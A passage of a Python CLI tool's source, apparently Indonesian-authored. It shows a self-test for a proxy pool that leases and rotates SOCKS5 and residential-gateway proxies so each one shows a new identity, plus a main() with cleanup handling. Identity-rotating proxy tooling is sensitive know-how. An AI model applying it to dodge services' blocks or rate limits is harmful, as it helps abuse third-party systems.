    m2 = pool.mint()
    assert m2 == "socks5://1.1.1.1:1080"
    assert pool.mint(avoid=m2) != m2

    async def _check_async():
        sc, d = await pool.handle_call("POST", "/lease", {"count": 2})
        assert sc == 200 and d["mode"] == "vpn" and d["slot_modes"] == ["vpn", "vpn"] and len(d["proxies"]) == 2
        sc_r, d_r = await pool.handle_call("POST", "/rotate", {"proxy": "socks5://1.1.1.1:1080"})
        assert sc_r == 200 and d_r["proxy"] != "socks5://1.1.1.1:1080"

        di_pool = LocalProxyPool([
            "gw.dataimpulse.com:823:u1:p1",
            "gw.dataimpulse.com:823:u2:p2",
        ], region_mode="sea")
        sc_di, d_di = await di_pool.handle_call("POST", "/lease", {"count": 2})
        assert sc_di == 200 and d_di["mode"] == "dataimpulse" and d_di["slot_modes"] == ["dataimpulse", "dataimpulse"]
        assert "__cr." in d_di["proxies"][0] and ";sessid." in d_di["proxies"][0]
        assert _proxy_identity(di_pool.mint(avoid=d_di["proxies"][0])) != _proxy_identity(d_di["proxies"][0])

    asyncio.run(_check_async())
    with tempfile.TemporaryDirectory() as td:
        td_p = Path(td)
        out_f = td_p / "batch.txt"
        n = generate_batch_file(out_f, 5, seen_db=td_p / "seen.db")
        assert n == 5 and len(out_f.read_text(encoding="utf-8").splitlines()) == 5
    print("[✓] cli_proxy self-test passed!")


def main() -> None:
    if "--selftest" in sys.argv:
        _run_selftest()
        return
    ran_session = False
    try:
        cfg = _prompt_config()
        ran_session = True
        asyncio.run(run_cli_session(cfg))
    except (KeyboardInterrupt, asyncio.CancelledError, EOFError):
        print(f"\n{obv.c(obv.GOLD)}[!] Dihentikan dengan aman oleh user.{obv.W}")
    finally:
        if ran_session:
            prev_clean_sig = signal.getsignal(signal.SIGINT)
            with contextlib.suppress(Exception):
                signal.signal(signal.SIGINT, signal.SIG_IGN)
            try:
                obv._emergency_cleanup()
            finally:
                with contextlib.suppress(Exception):
                    signal.signal(signal.SIGINT, prev_clean_sig)


if __name__ == "__main__":
    main()
